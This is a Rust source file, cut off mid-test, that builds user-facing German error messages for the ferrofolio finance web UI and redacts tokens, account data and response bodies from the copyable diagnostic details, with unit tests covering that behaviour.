//! What went wrong, in words for the user, plus the lines someone fixing it
//! needs. Requests carry passwords, answers carry finances or session tokens
//! and banks name people and accounts, so `details` quote no body except for
//! the title of a page and the cause the backend tells admins: people paste
//! those lines into public bug reports.

use ferrofolio_types::{ApiError, password};
use serde::de::DeserializeOwned;

use crate::api::{Error, FOREIGN};

/// An error as shown to the user.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Problem {
    pub message: String,
    /// Technical lines to look at and copy.
    pub details: Option<String>,
}

impl Problem {
    /// For failures behind a redirect, which only leave a line in the log.
    pub fn in_log(message: &str, search: &str) -> Self {
        Self {
            message: message.into(),
            details: Some(format!("docker compose logs backend | grep \"{search}\"")),
        }
    }

    pub fn prefixed(self, prefix: &str) -> Self {
        Self {
            message: format!("{prefix}: {}", self.message),
            ..self
        }
    }
}

impl From<String> for Problem {
    fn from(message: String) -> Self {
        Self {
            message,
            details: None,
        }
    }
}

impl From<&str> for Problem {
    fn from(message: &str) -> Self {
        message.to_owned().into()
    }
}

impl From<Error> for Problem {
    fn from(e: Error) -> Self {
        Self {
            message: e.message,
            details: e.details,
        }
    }
}

const UNREACHABLE: &str = "Backend nicht erreichbar";
const MAX_EXCERPT: usize = 300;

/// A request as the browser sent it.
#[derive(Debug, Clone)]
pub struct Sent {
    pub time: String,
    pub method: String,
    pub url: String,
    /// Origin of the web UI.
    pub page: String,
    /// The backend answered this page before, so the settings are right.
    pub reached: bool,
}

/// An answer that did not come from the ferrofolio API.
#[derive(Debug, Clone, Default)]
pub struct Answer {
    pub status: u16,
    pub content_type: String,
    /// Where a redirect led, if there was one.
    pub redirected_to: Option<String>,
    pub body: String,
}

impl Answer {
    pub fn is_page(&self) -> bool {
        self.content_type.starts_with("text/html") || self.body.trim_start().starts_with('<')
    }

    /// JSON may hold balances or a session token, even if it is cut off.
    fn is_json(&self) -> bool {
        self.body.trim_start().starts_with(['{', '[', '"'])
    }
}

impl Sent {
    /// Scheme and host of the backend.
    fn backend(&self) -> String {
        match self.url.split_once("://") {
            Some((scheme, rest)) => {
                let host = rest.split(['/', '?', '#']).next().unwrap_or_default();
                format!("{scheme}://{host}")
            }
            None => self.page.clone(),
        }
    }

    fn line(&self, outcome: &str) -> String {
        format!(
            "{} {} {} → {outcome}",
            self.time,
            self.method,
            without_query(&self.url)
        )
    }

    /// The browser got no answer. It does not tell pages why, so name what
    /// can be told from the addresses.
    pub fn unanswered(&self, reason: &str, offline: bool) -> Error {
        let backend = self.backend();
        let message = if offline {
            "Dieses Gerät ist gerade offline. Bitte prüfe die Internet- oder WLAN-Verbindung.".to_owned()
        } else if self.reached {
            format!(
                "Der Browser bekommt von {backend} gerade keine Antwort mehr. Meist startet das Backend neu oder \
                 die Verbindung war kurz weg. Versuche es gleich noch einmal."
            )
        } else if is_local(&backend) && !is_local(&self.page) {
            format!(
                "Als Backend ist {backend} eingestellt, also das Gerät, an dem du gerade sitzt. \
                 Trage in FERROFOLIO_API_URL die Adresse ein, unter der dein Browser das Backend erreicht."
            )
        } else if self.page.starts_with("https://") && backend.starts_with("http://") && !is_local(&backend) {
            format!(
                "Diese Seite läuft über HTTPS, das Backend aber unverschlüsselt über {backend}. \
                 Das blockiert der Browser. FERROFOLIO_API_URL braucht eine Adresse mit https://."
            )
        } else {
            let mut m = format!(
                "Der Browser bekommt von {backend} keine Antwort. Prüfe, ob der Backend-Container läuft \
                 und ob die Adresse von diesem Gerät aus erreichbar ist."
            );
            if backend == self.page {
                m.push_str(
                    " Ist eine Anmeldung vorgeschaltet, kann sie abgelaufen sein: Lade dann die Seite neu.",
                );
            } else {
                m.push_str(&format!(
                    " Läuft er, fehlt vermutlich {} in FERROFOLIO_CORS_ORIGINS.",
                    self.page
                ));
            }
            m
        };
        Error {
            status: 0,
            code: "network".into(),
            title: UNREACHABLE,
            message,
            details: Some(self.line(&excerpt(reason))),
        }
    }

    /// The web UI's own container does not answer (any more).
    pub fn web_ui_gone(&self, reason: &str, offline: bool) -> Error {
        if offline {
            return self.unanswered(reason, true);
        }
        Error {
            status: 0,
            code: "network".into(),
            title: "Web-Oberfläche nicht erreichbar",
            message: format!(
                "Der Browser kann die Einstellungen der Web-Oberfläche nicht von {} laden. Prüfe, ob der \
                 Web-Container läuft, und lade die Seite neu.",
                self.page
            ),
            details: Some(self.line(&excerpt(reason))),
        }
    }

    /// Reads a successful answer.
    pub fn decode<T: DeserializeOwned>(&self, answer: &Answer, web_version: &str) -> Result<T, Error> {
        let text = if answer.body.is_empty() {
            "null"
        } else {
            &answer.body
        };
        serde_json::from_str(text).map_err(|e| {
            if answer.body.is_empty() || e.is_syntax() || e.is_eof() {
                self.foreign(answer)
            } else {
                self.unknown_format(answer.status, &e, web_version)
            }
        })
    }

    /// Explains an answer that is an error.
    pub fn failure(&self, answer: &Answer) -> Error {
        match serde_json::from_str::<ApiError>(&answer.body) {
            Ok(e) => self.refused(answer.status, e),
            Err(_) => self.foreign(answer),
        }
    }

    /// Something other than the backend answered: a reverse proxy, a login
    /// in front of it or the web UI's own container.
    fn foreign(&self, answer: &Answer) -> Error {
        let backend = self.backend();
        let status = answer.status;
        let title = page_title(&answer.body).filter(|_| answer.is_page() && !answer.is_json());
        // Exactly: proxies put the host name in the titles of error pages.
        let own_ui = title.as_deref() == Some("ferrofolio");
        let message = match status {
            200..=299 if own_ui => format!(
                "Unter {backend} antwortet die Web-Oberfläche statt des Backends. Prüfe zuerst, ob der \
                 Backend-Container läuft. Läuft er, leite /api/ im Reverse-Proxy an ihn weiter oder trage in \
                 FERROFOLIO_API_URL seine Adresse ein."
            ),
            504 | 524 => format!(
                "Das Backend hat dem Server unter {backend} nicht rechtzeitig geantwortet (HTTP {status}). \
                 Vielleicht läuft die Aktion noch: Lade die Seite gleich neu. Passiert das öfter, erhöhe das \
                 Zeitlimit im Reverse-Proxy."
            ),
            502 | 503 | 520..=523 | 530 => format!(
                "Der Server unter {backend} antwortet, erreicht das Backend dahinter aber nicht (HTTP {status}). \
                 Meist ist der Backend-Container gestoppt oder startet gerade."
            ),
            413 => "Die Datei ist größer, als der Reverse-Proxy erlaubt (HTTP 413). \
                    Erhöhe dort die Grenze, bei nginx mit client_max_body_size."
                .to_owned(),
            401 | 403 | 407 => format!(
                "Der Zugriff auf {backend} wurde abgelehnt (HTTP {status}), bevor das Backend gefragt wurde. \
                 Prüfe Reverse-Proxy, Firewall und eine vorgeschaltete Anmeldung."
            ),
            404 | 405 => format!(
                "Unter {backend} gibt es diese Schnittstelle nicht (HTTP {status}). Nach einem Neustart \
                 dauert es ein paar Sekunden, versuche es dann noch einmal. Bleibt es dabei, prüfe, ob der \
                 Backend-Container läuft und dieselbe Version hat wie die Web-Oberfläche, dann FERROFOLIO_API_URL \
                 und die Weiterleitung von /api/ im Reverse-Proxy."
            ),
            200..=299 if answer.is_page() => format!(
                "Unter {backend} antwortet eine andere Webseite{} statt des Backends, zum Beispiel der \
                 Reverse-Proxy oder eine vorgeschaltete Anmeldung.",
                title.as_deref().map(|t| format!(" („{t}“)")).unwrap_or_default()
            ),
            200..=299 => format!(
                "Die Antwort von {backend} stammt nicht vom ferrofolio-Backend. Prüfe FERROFOLIO_API_URL und den \
                 Reverse-Proxy."
            ),
            _ => format!(
                "Der Server unter {backend} meldet einen Fehler (HTTP {status}), der vermutlich nicht vom \
                 ferrofolio-Backend stammt."
            ),
        };
        let mut outcome = format!("HTTP {status}");
        if !answer.content_type.is_empty() {
            outcome.push_str(&format!(", {}", excerpt(&answer.content_type)));
        }
        if let Some(url) = &answer.redirected_to {
            outcome.push_str(&format!(", weitergeleitet nach {}", without_query(url)));
        }
        let mut details = self.line(&outcome);
        if let Some(t) = &title {
            details.push_str(&format!("\nSeitentitel: {t}"));
        }
        Error {
            status,
            code: FOREIGN.into(),
            title: UNREACHABLE,
            message,
            details: Some(details),
        }
    }

    /// JSON, but not in the shape this web UI knows.
    fn unknown_format(&self, status: u16, reason: &serde_json::Error, web_version: &str) -> Error {
        Error {
            status,
            code: "format".into(),
            title: "Unbekannte Antwort vom Backend",
            message: "Das Backend antwortet anders, als die Web-Oberfläche es erwartet. Meist haben beide \
                      verschiedene Versionen: Bring beide Container auf denselben Stand und lade die Seite neu."
                .into(),
            details: Some(format!(
                "{}\nWeb-Oberfläche {web_version}: {}",
                self.line(&format!("HTTP {status}")),
                position(reason)
            )),
        }
    }

    /// The backend reported an error itself.
    fn refused(&self, status: u16, error: ApiError) -> Error {
        let Some(id) = error.error_id.as_deref().filter(|id| is_error_id(id)) else {
            let problem = backend_message(&error.message);
            return Error {
                status,
                code: error.code,
                title: "Fehler im Backend",
                message: problem.message,
                details: problem
                    .details
                    .map(|d| format!("{}\n{d}", self.line(&format!("HTTP {status}")))),
            };
        };
        let cause = match &error.cause {
            Some(cause) => one_line(cause),
            None => format!("docker compose logs backend | grep {id}"),
        };
        Error {
            status,
            title: "Fehler im Backend",
            message: format!(
                "Im Backend ist ein Fehler aufgetreten. Sein Log nennt die Ursache unter der Fehler-ID {id}."
            ),
            details: Some(format!(
                "{}\n{cause}",
                self.line(&format!("HTTP {status}, Fehler-ID {id}"))
            )),
            code: error.code,
        }
    }
}

/// The id ends up in a shell command to copy.
fn is_error_id(id: &str) -> bool {
    id.len() == 8 && id.bytes().all(|b| b.is_ascii_hexdigit())
}

/// Checks the configured address of the backend.
pub fn api_base(api_url: &str) -> Result<String, Error> {
    let base = api_url.trim_end_matches('/');
    // Anywhere: browsers also read `//me:pw@host` and `https:///me:pw@host`
    // as credentials.
    if base.contains('@') {
        return Err(bad_config(
            "api_url: enthält ein @, Zugangsdaten sind nicht erlaubt".into(),
        ));
    }
    let host = base.split_once("://").map_or("", |(_, rest)| rest);
    if base.is_empty() || base.starts_with('/') || !host.is_empty() {
        return Ok(base.to_owned());
    }
    Err(bad_config("api_url: https:// oder http:// fehlt".into()))
}

/// The web container's own settings are missing or unusable.
pub fn bad_config(details: String) -> Error {
    Error {
        status: 0,
        code: "config".into(),
        title: "Web-Oberfläche nicht eingerichtet",
        message:
            "Die Adresse des Backends fehlt oder ist ungültig. Prüfe FERROFOLIO_API_URL beim Web-Container \
                  (mit https:// oder http:// am Anfang, ohne Zugangsdaten) und starte ihn neu."
                .into(),
        details: Some(details),
    }
}

/// serde quotes the offending value, which may be an amount or a name.
pub fn position(e: &serde_json::Error) -> String {
    let text = e.to_string();
    let text = text.rsplit_once(" at line ").map_or(&*text, |(t, _)| t);
    let kind = if text.starts_with("missing field") {
        text.to_owned()
    } else if text.starts_with("unknown variant") {
        let known = text.rsplit_once(", expected ").map_or("", |(_, known)| known);
        format!("unknown variant, expected {known}")
    } else {
        "unerwarteter Wert".to_owned()
    };
    format!("{} (Zeile {}, Spalte {})", excerpt(&kind), e.line(), e.column())
}

fn is_local(origin: &str) -> bool {
    let host = origin.split_once("://").map_or(origin, |(_, h)| h);
    let name = match host.strip_prefix('[') {
        Some(v6) => v6.split(']').next().unwrap_or_default(),
        None => host.split(':').next().unwrap_or_default(),
    };
    name == "localhost"
        || name.ends_with(".localhost")
        || name.parse::<std::net::IpAddr>().is_ok_and(|ip| ip.is_loopback())
}

fn without_query(url: &str) -> &str {
    url.split(['?', '#']).next().unwrap_or_default()
}

fn one_line(text: &str) -> String {
    text.split(|c: char| c.is_whitespace() || c.is_control())
        .filter(|w| !w.is_empty())
        .collect::<Vec<_>>()
        .join(" ")
}

pub fn excerpt(text: &str) -> String {
    let text = one_line(text);
    if text.chars().count() <= MAX_EXCERPT {
        return text;
    }
    text.chars().take(MAX_EXCERPT).chain(['…']).collect()
}

fn page_title(html: &str) -> Option<String> {
    // ASCII only, so the offsets stay valid for the original.
    let lower = html.to_ascii_lowercase();
    let start = lower.find("<title")?;
    let start = start + lower[start..].find('>')? + 1;
    let end = start + lower[start..].find("</title")?;
    Some(excerpt(&html[start..end])).filter(|t| !t.is_empty())
}

/// German texts for the backend's most common messages.
pub fn backend_message(message: &str) -> Problem {
    let known = [
        (
            "wrong username or password",
            "Benutzername oder Passwort ist falsch.",
        ),
        (
            "sign-up needs an invitation",
            "Für die Registrierung brauchst du eine Einladung.",
        ),
        ("sign-up is closed", "Die Registrierung ist geschlossen."),
        (
            "sign-up is only possible with single sign-on",
            "Registrierung nur über Single Sign-on.",
        ),
        ("this username is taken", "Dieser Benutzername ist vergeben."),
        (
            "the invitation is invalid, used or expired",
            "Die Einladung ist ungültig, verbraucht oder abgelaufen.",
        ),
        (
            "passkey verification failed",
            "Der Passkey konnte nicht geprüft werden.",
        ),
        (
            "accounts with single sign-on cannot add passkeys",
            "Konten mit Single Sign-on können keine Passkeys hinzufügen.",
        ),
        (
            "the confirmation is no longer valid; start again",
            "Die Bestätigung gilt nicht mehr. Bitte versuche es noch einmal.",
        ),
        (
            "confirmation with an existing passkey is required",
            "Dieses Konto hat kein Passwort mehr. Lade die Seite neu und bestätige mit einem vorhandenen Passkey.",
        ),
        (
            "the passkey request expired; start again",
            "Die Passkey-Abfrage ist abgelaufen. Bitte versuche es noch einmal.",
        ),
        (
            "too many failed attempts; try again in 15 minutes",
            "Zu viele Fehlversuche. Bitte in 15 Minuten erneut versuchen.",
        ),
        (
            "a backup is being restored; try again in a moment",
            "Gerade wird ein Backup eingespielt. Bitte versuche es gleich noch einmal.",
        ),
        (
            "the server is busy, for example with a bank sync",
            "Der Server ist gerade beschäftigt, zum Beispiel mit einem Bankabruf. Es wurde nichts geändert. Bitte versuche es später noch einmal.",
        ),
        (
            "backup not found",
            "Dieses Backup gibt es nicht mehr. Lade die Seite neu.",
        ),
        (
            "this backup cannot be restored: it has no accounts",
            "Dieses Backup enthält keine Konten zum Anmelden und lässt sich deshalb nicht einspielen. Es wurde nichts geändert.",
        ),
        (
            "a backup is already being made or restored",
            "Es wird gerade schon ein Backup angelegt oder eingespielt.",
        ),
        (
            "an in-memory database cannot be backed up",
            "Diese Datenbank liegt nur im Arbeitsspeicher und lässt sich nicht sichern.",
        ),
        (
            "an in-memory database cannot be restored",
            "Diese Datenbank liegt nur im Arbeitsspeicher und lässt sich nicht ersetzen.",
        ),
        ("sign in required", "Bitte melde dich an."),
        ("this account has no password", "Dieses Konto hat kein Passwort."),
        (
            "viewers can only read this portfolio",
            "Mit Leserechten kannst du nichts ändern.",
        ),
        (
            "this ISIN is already in the account",
            "Diese ISIN gibt es in diesem Depot schon. Stückzahl und Käufe änderst du an der vorhandenen Position.",
        ),
        (
            "dates must be between 1900 and 2200",
            "Bitte prüfe das Datum: Das Jahr muss zwischen 1900 und 2200 liegen.",
        ),
        ("only the owner can do this", "Das darf nur der Besitzer."),
        (
            "name or holding_id is required",
            "Wähle eine Position oder gib einen Namen ein.",
        ),
        (
            "the target must be positive",
            "Der Zielbetrag muss über 0 liegen und darf nicht zu groß sein.",
        ),
        (
            "a portfolio can have at most 50 savings goals",
            "Mehr als 50 Sparziele sind nicht möglich.",
        ),
        (
            "a savings goal can use at most 20 accounts",
            "Ein Sparziel kann höchstens 20 Konten nutzen.",
        ),
        (
            "the accounts must be in the target's currency",
            "Ein Sparziel kann nur Konten in seiner Währung nutzen.",
        ),
        (
            "a credit card cannot hold savings",
            "Eine Kreditkarte kann nicht für ein Sparziel genutzt werden.",
        ),
        ("amount is too large", "Der Betrag ist zu groß."),
        ("quantity is too large", "Die Stückzahl ist zu groß."),
        ("price is too large", "Der Kurs ist zu groß."),
        ("cost_basis is too large", "Der Einstand ist zu groß."),
        ("fees is too large", "Die Gebühren sind zu hoch."),
        ("taxes is too large", "Die Steuern sind zu hoch."),
        (
            "the position's quantity and cost are too far apart",
            "Stückzahl und Einstand der Position passen nicht zusammen.",
        ),
        ("savings goal not found", "Dieses Sparziel gibt es nicht mehr."),
        (
            "the savings goal was deleted",
            "Dieses Sparziel gibt es nicht mehr.",
        ),
        ("account not found", "Dieses Konto oder Depot gibt es nicht mehr."),
        ("holding not found", "Diese Position gibt es nicht mehr."),
        ("savings plan not found", "Diesen Sparplan gibt es nicht mehr."),
        (
            "portfolio not found",
            "Dieses Portfolio gibt es nicht mehr, oder es ist nicht mehr für dich freigegeben.",
        ),
        (
            "name is longer than 100 characters",
            "Der Name darf höchstens 100 Zeichen lang sein.",
        ),
        (
            "internal server error",
            "Im Backend ist ein Fehler aufgetreten. Sein Log nennt die Ursache.",
        ),
        (
            "the bank's rate limit is reached",
            "Die Bank erlaubt gerade keine weiteren Abrufe. Bitte versuche es später noch einmal.",
        ),
        (
            "the application is still being saved or removed",
            "Die Anwendung wird gerade noch gespeichert oder entfernt. Bitte versuche es gleich noch einmal.",
        ),
        (
            "the bank connection has expired or was revoked",
            "Die Freigabe der Bank ist abgelaufen oder wurde widerrufen. Mit „Erneuern“ gibst du sie wieder frei.",
        ),
    ];
    if let Some((_, de)) = known.iter().find(|(en, _)| message.starts_with(en)) {
        return (*de).into();
    }
    if message.starts_with("password must have at least") {
        return format!(
            "Das Passwort braucht mindestens {} Zeichen.",
            password::MIN_LENGTH
        )
        .into();
    }
    if message.starts_with("password must have at most") {
        return "Das Passwort ist zu lang.".into();
    }
    if message.starts_with("username must be") {
        return "Benutzername: 3 bis 32 Zeichen, Buchstaben, Ziffern, Punkt, Unterstrich oder Bindestrich."
            .into();
    }
    if let Some(reason) = message.strip_prefix("this backup cannot be restored: ") {
        return Problem {
            message: "Dieses Backup lässt sich nicht einspielen. Es wurde nichts geändert.".into(),
            details: Some(excerpt(reason)),
        };
    }
    let with_details = [
        (
            "cannot reach Enable Banking",
            "Das Backend erreicht Enable Banking nicht. Prüfe, ob der Server ins Internet kommt und \
             api.enablebanking.com nicht blockiert ist.",
        ),
        (
            "Enable Banking answered",
            "Enable Banking hat mit einem Fehler geantwortet.",
        ),
        (
            "the bank consent could not be ended",
            "Die Freigabe bei der Bank ließ sich gerade nicht beenden. Bitte versuche es später noch einmal.",
        ),
    ];
    if let Some((_, de)) = with_details.iter().find(|(en, _)| message.starts_with(en)) {
        let (details, words) = split_bank_words(message);
        return Problem {
            message: match words {
                Some(words) => format!("{de} Die Meldung lautet: „{words}“"),
                None => (*de).to_owned(),
            },
            details: Some(details),
        };
    }
    message.into()
}

/// Splits an error about Enable Banking into what may be copied and what the
/// bank says, which can name people and accounts.
fn split_bank_words(message: &str) -> (String, Option<String>) {
    const ANSWERED: &str = "Enable Banking answered ";
    let Some(start) = message.find(ANSWERED) else {
        // Up to 0.2.0 the backend added the address, which names the account.
        let copy = message.split(" for url (").next().unwrap_or_default();
        return (excerpt(copy), None);
    };
    let answer = &message[start + ANSWERED.len()..];
    let status = answer
        .split(|c: char| !c.is_ascii_digit())
        .next()
        .unwrap_or_default();
    let copy = &message[..start + ANSWERED.len() + status.len()];
    let rest = &answer[status.len()..];
    // Only the backend puts a code right after the status. One further on may
    // as well be a name.
    let (code, words) = match rest.strip_prefix(" (").and_then(|r| r.split_once("): ")) {
        Some((code, words)) => (format!(" ({code})"), words),
        None => (String::new(), rest.trim_start_matches(": ")),
    };
    let words = words.trim_start();
    // The backend's own words: it writes them about successful answers only.
    if status.starts_with('2') && words.starts_with("unexpected answer (line ") {
        return (excerpt(message), None);
    }
    let readable = !words.is_empty() && !words.starts_with(['{', '[', '<']);
    (format!("{copy}{code}"), readable.then(|| excerpt(words)))
}

#[cfg(test)]
mod tests {
    use super::*;

    const HOME: &str = "https://finanzen.example.org";

    fn sent(url: &str, page: &str) -> Sent {
        Sent {
            time: "2026-12-22T23:31:00Z".into(),
            method: "GET".into(),
            url: url.into(),
            page: page.into(),
            reached: false,
        }
    }

    fn system() -> Sent {
        sent(&format!("{HOME}/api/v1/system"), HOME)
    }

    fn html(status: u16, body: &str) -> Answer {
        Answer {
            status,
            content_type: "text/html".into(),
            redirected_to: None,
            body: body.into(),
        }
    }

    #[test]
    fn the_web_ui_answering_for_the_backend_points_to_the_proxy() {
        let e = system().foreign(&html(
            200,
            "<!doctype html><html><head><TITLE>ferrofolio</TITLE></head></html>",
        ));
        assert_eq!(e.title, "Backend nicht erreichbar");
        assert!(
            e.message
                .contains("antwortet die Web-Oberfläche statt des Backends")
        );
        assert!(e.message.contains("/api/"));
        assert_eq!(
            e.details.unwrap(),
            "2026-12-22T23:31:00Z GET https://finanzen.example.org/api/v1/system → HTTP 200, text/html\n\
             Seitentitel: ferrofolio"
        );
    }

    #[test]
    fn a_login_page_in_front_is_named_and_its_tokens_are_not_shown() {
        let e = system().foreign(&Answer {
            redirected_to: Some("https://auth.example.org/login?rd=secret-token".into()),
            ..html(
                200,
                "<html><title>Anmelden</title><input value=\"csrf-token\"></html>",
            )
        });
        assert!(
            e.message.contains("andere Webseite („Anmelden“)"),
            "{}",
            e.message
        );
        let details = e.details.unwrap();
        assert!(details.contains("weitergeleitet nach https://auth.example.org/login\n"));
        assert!(!details.contains("token"), "{details}");
    }

    #[test]
    fn gateway_errors_say_that_the_backend_is_down() {
        for status in [502, 503, 521, 530] {
            // Cloudflare puts the host name in the title.
            let e = system().foreign(&html(
                status,
                "<title>ferrofolio.example.org | 502: Bad gateway</title>",
            ));
            assert!(
                e.message.contains("erreicht das Backend dahinter aber nicht"),
                "{status}"
            );
        }
        for status in [504, 524] {
            let e = system().foreign(&html(status, "<title>504 Gateway Time-out</title>"));
            assert!(e.message.contains("nicht rechtzeitig"), "{status}");
        }
        let other = system().foreign(&html(500, ""));
        assert!(other.message.contains("HTTP 500"));
    }

    #[test]
    fn a_page_title_becomes_one_short_line() {
        let e = system().foreign(&html(
            200,
            &format!("<title>not\r\n  here\u{1b}[31m {}</title>", "x".repeat(900)),
        ));
        let details = e.details.unwrap();
        let line = details.lines().nth(1).unwrap();
        assert!(line.starts_with("Seitentitel: not here [31m xxx"), "{line}");
        assert!(line.chars().count() < 320);
        assert_eq!(details.lines().count(), 2);
    }

    #[test]
    fn other_text_is_not_quoted() {
        for body in ["1234.56", "1234.", "Vera Geheim"] {
            for content_type in ["", "text/plain", "application/json"] {
                let e = system().failure(&Answer {
                    status: 500,
                    content_type: content_type.into(),
                    body: body.into(),
                    ..Answer::default()
                });
                assert!(!e.message.contains(body), "{}", e.message);
                assert_eq!(e.details.unwrap().lines().count(), 1, "{content_type}: {body}");
            }
        }
    }

    #[test]
    fn no_answer_names_what_the_addresses_tell() {
        let text =
            |url: &str, page: &str, offline| sent(url, page).unanswered("Failed to fetch", offline).message;
        assert!(text("https://api.example.org/x", HOME, true).contains("offline"));
        assert!(text("http://localhost:8080/x", HOME, false).contains("an dem du gerade sitzt"));
        assert!(text("http://nas.example.org/x", HOME, false).contains("blockiert der Browser"));
        let cors = text("https://api.example.org/x", HOME, false);
        assert!(
            cors.contains(&format!("{HOME} in FERROFOLIO_CORS_ORIGINS")),
            "{cors}"
        );
        let same = text(&format!("{HOME}/x"), HOME, false);
        assert!(!same.contains("CORS"), "{same}");
        assert!(same.contains("Anmeldung vorgeschaltet"), "{same}");
        let dev = text("http://localhost:8080/x", "http://localhost:3000", false);
        assert!(!dev.contains("gerade sitzt"), "{dev}");
    }

    #[test]
    fn a_backend_that_answered_before_is_not_misconfigured() {
        let e = Sent {
            reached: true,
            ..sent("https://api.example.org/x", HOME)
        }
        .unanswered("Failed to fetch", false);
        assert!(e.message.contains("gerade keine Antwort mehr"));
        assert!(!e.message.contains("FERROFOLIO_"), "{}", e.message);
    }

    #[test]
    fn relative_api_addresses_mean_the_page_itself() {
        assert_eq!(sent("/api/v1/system", HOME).backend(), HOME);
    }

    #[test]
    fn local_addresses() {
        for origin in ["http://localhost:8080", "http://127.0.0.1", "http://[::1]:8080"] {
            assert!(is_local(origin), "{origin}");
        }
        for origin in [
            "http://nas:8080",
            "https://localhost.example.org",
            "http://127.example.org:8080",
            "http://10.0.0.1",
        ] {
            assert!(!is_local(origin), "{origin}");
        }
    }

    #[test]
    fn a_different_version_is_named_without_quoting_values() {
        #[derive(Debug, serde::Deserialize)]
        struct Balance {
            #[allow(dead_code)]
            amount: u32,
        }
        let wrong = serde_json::from_str::<Balance>(r#"{"amount":"12345.67"}"#).unwrap_err();
        let e = system().unknown_format(200, &wrong, "v0.2.0");
        assert!(e.message.contains("verschiedene Versionen"));
        let details = e.details.unwrap();
        assert!(!details.contains("12345"), "{details}");
        assert!(details.contains("Web-Oberfläche v0.2.0: unerwarteter Wert (Zeile 1, Spalte"));

        let missing = serde_json::from_str::<Balance>("{}").unwrap_err();
        let details = system().unknown_format(200, &missing, "v0.2.0").details.unwrap();
        assert!(details.contains("missing field `amount` (Zeile 1"), "{details}");
    }

    #[test]
    fn an_unknown_variant_names_the_known_ones_but_not_the_value() {
        for value in ["geheim", "geheim, expected geheim", "geheim at line 7"] {
            let e =
                serde_json::from_str::<ferrofolio_types::banking::ConnectionStatus>(&format!("\"{value}\""))
                    .unwrap_err();
            let text = position(&e);
            assert!(!text.contains("geheim"), "{text}");
            assert!(text.starts_with("unknown variant, expected one of `"), "{text}");
            assert!(text.contains("(Zeile 1, Spalte"), "{text}");
        }
    }

    #[test]
    fn internal_errors_show_the_cause_or_how_to_find_it() {
        let error = ApiError {
            error_id: Some("1a2b3c4d".into()),
            ..ApiError::new("internal", "internal server error")
        };
        let e = system().refused(500, error.clone());
        assert!(e.message.contains("Fehler-ID 1a2b3c4d"));
        assert!(
            e.details
                .unwrap()
                .ends_with("HTTP 500, Fehler-ID 1a2b3c4d\ndocker compose logs backend | grep 1a2b3c4d")
        );
        let e = system().refused(
            500,
            ApiError {
                cause: Some("database error:\nno such table".into()),
                ..error
            },
        );
        assert!(e.details.unwrap().ends_with("\ndatabase error: no such table"));
    }

    #[test]
    fn what_the_user_can_fix_needs_no_technical_lines() {
        let e = system().refused(
            401,
            ApiError::new("bad_credentials", "wrong username or password"),
        );
        assert_eq!(e.message, "Benutzername oder Passwort ist falsch.");
        assert_eq!(e.details, None);
    }

    #[test]
    fn refusals_are_explained_in_german() {
        for (message, text) in [
            ("savings goal not found", "Dieses Sparziel gibt es nicht mehr."),
            (
                "the savings goal was deleted",
                "Dieses Sparziel gibt es nicht mehr.",
            ),
            ("account not found", "Dieses Konto oder Depot gibt es nicht mehr."),
            ("holding not found", "Diese Position gibt es nicht mehr."),
            ("savings plan not found", "Diesen Sparplan gibt es nicht mehr."),
            (
                "portfolio not found",
                "Dieses Portfolio gibt es nicht mehr, oder es ist nicht mehr für dich freigegeben.",
            ),
            (
                "name is longer than 100 characters",
                "Der Name darf höchstens 100 Zeichen lang sein.",
            ),
            (
                "dates must be between 1900 and 2200",
                "Bitte prüfe das Datum: Das Jahr muss zwischen 1900 und 2200 liegen.",
            ),
            ("amount is too large", "Der Betrag ist zu groß."),
            ("quantity is too large", "Die Stückzahl ist zu groß."),
            ("price is too large", "Der Kurs ist zu groß."),
            ("cost_basis is too large", "Der Einstand ist zu groß."),
            ("fees is too large", "Die Gebühren sind zu hoch."),
            ("taxes is too large", "Die Steuern sind zu hoch."),
            ("the request is too large", "the request is too large"),
            (
                "the accounts must be in the target's currency",
                "Ein Sparziel kann nur Konten in seiner Währung nutzen.",
            ),
            (
                "a credit card cannot hold savings",
                "Eine Kreditkarte kann nicht für ein Sparziel genutzt werden.",
            ),
        ] {
            assert_eq!(backend_message(message).message, text);
        }
    }

    #[test]
    fn bank_errors_keep_the_original_as_details() {
        let p = backend_message("cannot reach Enable Banking: dns error");
        assert!(p.message.contains("api.enablebanking.com"));
        assert_eq!(p.details.unwrap(), "cannot reach Enable Banking: dns error");
    }

    #[test]
    fn the_words_of_a_bank_are_shown_but_not_copied() {
        let p = backend_message(
            "Enable Banking answered 400 (ASPSP_ERROR): account DE89370400440532013000 of Vera Geheim is locked",
        );
        assert!(
            p.message
                .ends_with("„account DE89370400440532013000 of Vera Geheim is locked“"),
            "{}",
            p.message
        );
        assert_eq!(p.details.unwrap(), "Enable Banking answered 400 (ASPSP_ERROR)");

        for words in [
            "DE89370400440532013000: locked",
            "VERA_GEHEIM: locked",
            "(VERA_GEHEIM): locked",
            "Vera Geheim",
            "unexpected answer (line 1 of Vera Geheim)",
            "transaction is too large",
        ] {
            let p = backend_message(&format!("Enable Banking answered 400: {words}"));
            assert!(p.message.contains(words), "{}", p.message);
            assert_eq!(p.details.unwrap(), "Enable Banking answered 400");
        }

        let p = backend_message(
            "the bank consent could not be ended, try again later: Enable Banking answered 500 (A_B): Vera Geheim",
        );
        assert!(p.message.contains("„Vera Geheim“"), "{}", p.message);
        assert_eq!(
            p.details.unwrap(),
            "the bank consent could not be ended, try again later: Enable Banking answered 500 (A_B)"
        );
    }

    #[test]
    fn errors_stored_by_older_backends_are_not_copied_either() {
        for body in [
            r#"{"iban":"DE89370400440532013000"}"#,
            "\n<html><title>502</title></html>",
        ] {
            let p = backend_message(&format!("Enable Banking answered 500: {body}"));
            assert_eq!(p.message, "Enable Banking hat mit einem Fehler geantwortet.");
            assert_eq!(p.details.unwrap(), "Enable Banking answered 500");
        }

        let p = backend_message(
            "Enable Banking answered 200: unexpected answer: invalid type: floating point `1234.56`",
        );
        assert_eq!(p.details.unwrap(), "Enable Banking answered 200");

        let p = backend_message(
            "cannot reach Enable Banking: error sending request for url (https://x.example.org/accounts/uid-1)",
        );
        assert_eq!(
            p.details.unwrap(),
            "cannot reach Enable Banking: error sending request"
        );
    }

    #[test]
    fn where_a_banks_answer_was_unexpected_is_copied() {
        let text = "Enable Banking answered 200: unexpected answer (line 1, column 8)";
        let p = backend_message(text);
        assert_eq!(p.message, "Enable Banking hat mit einem Fehler geantwortet.");
        assert_eq!(p.details.unwrap(), text);
    }

    #[test]
    fn queries_stay_out_of_the_details() {
        let e = sent(&format!("{HOME}/api/v1/x?q=secret"), HOME).unanswered("Failed to fetch", false);
        assert!(!e.details.unwrap().contains("secret"));
    }

    #[test]
    fn json_is_never_quoted_even_if_it_is_damaged() {
